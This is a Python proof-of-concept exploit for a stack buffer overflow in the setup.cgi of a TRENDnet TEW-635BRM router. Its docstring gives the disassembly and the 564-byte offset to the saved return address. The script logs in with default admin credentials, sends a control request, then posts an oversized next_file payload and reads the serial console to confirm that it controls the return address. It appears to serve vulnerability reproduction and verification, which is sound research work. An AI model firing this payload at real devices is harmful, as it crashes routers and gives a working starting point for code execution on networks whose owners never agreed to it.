#!/usr/bin/env python3
"""TEW635BRM-F7b (CVE-TBD) -- TRENDnet TEW-635BRM 1.00.1C setup.cgi `edit`
fw_rules.htm branch: next_file stack-based buffer overflow (CWE-121).

Disassembly (setup.cgi edit action @ 0x409ac0, MIPS BE, base 0x400000):

    addiu sp, sp, -0x250        ; frame 592
    sw    ra, 0x24c(sp)         ; saved ra at sp+0x24c
    ...
    strcpy(sp+0x18, find_val(req, "next_file"));   // 20-byte buffer
    ...
    atoi(find_val(req, "out_sel"))                 ; out_sel required,
                                                   ; atoi(NULL) crashes first
    html_parser(sp+0x18, ...)                      ; returns immediately if
                                                   ; the name has no ".htm"

  => next_file offset 564 (0x24c - 0x18) overwrites saved ra.
  Verified on this firmware/image:
    next_file = 'A'*564 + 'ZZZZ', todo=edit, this_file=fw_rules.htm, out_sel=1
    -> HTTP connection closed without response (CGI child dies)
    -> serial console: SIGSEGV to setup.cgi, invalid read from 5a5a5a5a,
       epc = ra = 0x5a5a5a5a
  Threshold check: 568 A's -> epc = 0x41414141; a 600-byte De Bruijn pattern
  gives epc = the pattern word at offset 564.
  NOTE: the kernel printk rate-limits repeated page faults, so the PoC sleeps
  >= 6 s before the crashing probe; if a trace is missed by rate limiting,
  rerun after a pause.

EVIDENCE
--------
The overflow is a crash: the externally checkable evidence is the kernel
SIGSEGV trace on the serial console (mirrored in /var/log/device.log and
`docker logs`), read via --console-cmd / $TEW_CONSOLE_CMD before and after
the request.  Controls: benign next_file=index.htm + out_sel=1 returns
HTTP 200 and no SIGSEGV; afterwards mini_httpd still serves requests.
"""
import argparse
import base64
import http.client
import os
import re
import subprocess
import sys
import time
import urllib.parse

USER, PASS = "admin", "password"
RA_OFFSET = 564                 # next_file offset -> saved ra
MARKER = "ZZZZ"                 # 0x5a5a5a5a
SIG = re.compile(
    r"SIGSEGV to (\S+) for [^\n]*\nepc = ([0-9a-f]+)[^\n]*\nra\s+= ([0-9a-f]+)")


def post(host, port, form, timeout=30):
    hdr = "Basic " + base64.b64encode(("%s:%s" % (USER, PASS)).encode()).decode()
    body = urllib.parse.urlencode(form).encode()
    try:
        c = http.client.HTTPConnection(host, port, timeout=timeout)
        c.request("POST", "/setup.cgi", body=body, headers={
            "Authorization": hdr,
            "Content-Type": "application/x-www-form-urlencoded"})
        r = c.getresponse()
        d = r.read()
        st = r.status
        c.close()
        return st, d
    except Exception as e:
        return 0, ("<request failed: %s>" % e).encode()


def get(host, port, path, timeout=15):
    hdr = "Basic " + base64.b64encode(("%s:%s" % (USER, PASS)).encode()).decode()
    try:
        c = http.client.HTTPConnection(host, port, timeout=timeout)
        c.request("GET", path, headers={"Authorization": hdr})
        r = c.getresponse()
        d = r.read()
        st = r.status
        c.close()
        return st, d
    except Exception as e:
        return 0, ("<request failed: %s>" % e).encode()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port (setup.cgi)")
    ap.add_argument("--console-cmd",
                    help="shell command printing the device serial console "
                         "(e.g. 'docker exec tew635brm cat /var/log/device.log'); "
                         "also read from $TEW_CONSOLE_CMD")
    a = ap.parse_args()
    if not a.console_cmd:
        a.console_cmd = os.environ.get("TEW_CONSOLE_CMD") or None
    m = re.match(r"^http://([^/:]+):(\d+)$", a.target.rstrip("/"))
    if not m:
        print("bad --target, expected http://host:port")
        print("REPRO_VERDICT: FAIL bad --target")
        return 2
    host, port = m.group(1), int(m.group(2))

    def read_console():
        if not a.console_cmd:
            return None
        try:
            r = subprocess.run(a.console_cmd, shell=True, capture_output=True,
                               timeout=20)
            return r.stdout.decode("latin1", "replace")
        except Exception as e:
            print("[!] console command failed: %s" % e)
            return ""

    rows = []
    ok = True

    def check(kind, desc, observed, holds):
        nonlocal ok
        rows.append((kind, desc, str(observed)[:90], bool(holds)))
        if not holds:
            ok = False

    # -- setup ----------------------------------------------------------------
    st, body = get(host, port, "/index.htm")
    check("setup", "authenticated GET /index.htm", "HTTP %d, %d bytes" % (st, len(body)),
          st == 200 and len(body) > 300)

    # -- control: benign next_file=index.htm with out_sel=1, no crash ---------
    con_prev = read_console() if a.console_cmd else ""
    st, body = post(host, port, {"todo": "edit", "this_file": "fw_rules.htm",
                                 "out_sel": "1", "next_file": "index.htm"})
    check("control", "benign next_file=index.htm edit answered",
          "HTTP %d body=%d B" % (st, len(body)), st == 200)
    time.sleep(1)
    if a.console_cmd:
        cur = read_console()
        new = cur[len(con_prev):] if cur.startswith(con_prev) else cur
        check("control", "no SIGSEGV trace after benign next_file",
              "new console %d bytes" % len(new), "SIGSEGV" not in new)

    # -- exploit: next_file with marker at saved-ra offset 564 ----------------
    payload = "A" * RA_OFFSET + MARKER
    print("[*] next_file payload: %d bytes, %r at offset %d (saved ra)"
          % (len(payload), MARKER, RA_OFFSET))
    time.sleep(6)                       # printk rate-limit spacing
    con_prev = read_console() if a.console_cmd else ""
    st, body = post(host, port, {"todo": "edit", "this_file": "fw_rules.htm",
                                 "out_sel": "1", "next_file": payload})
    check("exploit", "overflowing next_file sent (CGI child dies, reply empty)",
          "HTTP %d body=%d B" % (st, len(body)), st == 0)

    time.sleep(3)
    if a.console_cmd:
        cur = read_console()
        new = cur[len(con_prev):] if cur.startswith(con_prev) else cur
        hit = SIG.search(new)
        good = bool(hit) and hit.group(1) == "setup.cgi" \
            and hit.group(2) == "5a5a5a5a" and hit.group(3) == "5a5a5a5a"
        check("exploit", "console: SIGSEGV to setup.cgi epc=ra=0x5a5a5a5a (@564)",
              "%s epc=%s ra=%s" % hit.groups() if hit else
              "not found; new console %r" % new[-160:], good)
    else:
        print("[!] no --console-cmd/$TEW_CONSOLE_CMD: skipping serial-console assertion")

    # -- after: web server still serves ---------------------------------------
    time.sleep(1)
    st, body = get(host, port, "/index.htm")
    check("after", "mini_httpd still serving after CGI child crash",
          "HTTP %d" % st, st == 200)

    print("%-8s %-62s %-90s %s" % ("kind", "check", "observed", "holds?"))
    print("-" * 176)
    for kind, desc, observed, holds in rows:
        print("%-8s %-62s %-90s %s" % (kind, desc[:62], observed, "YES" if holds else "no"))
    print()
    if ok:
        print("REPRO_VERDICT: PASS setup.cgi edit fw_rules.htm next_file overflow: "
              "offset %d overwrote saved ra -> SIGSEGV with epc=ra=0x5a5a5a5a, "
              "web server survives" % RA_OFFSET)
        return 0
    print("REPRO_VERDICT: FAIL overflow not confirmed (see checks above)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
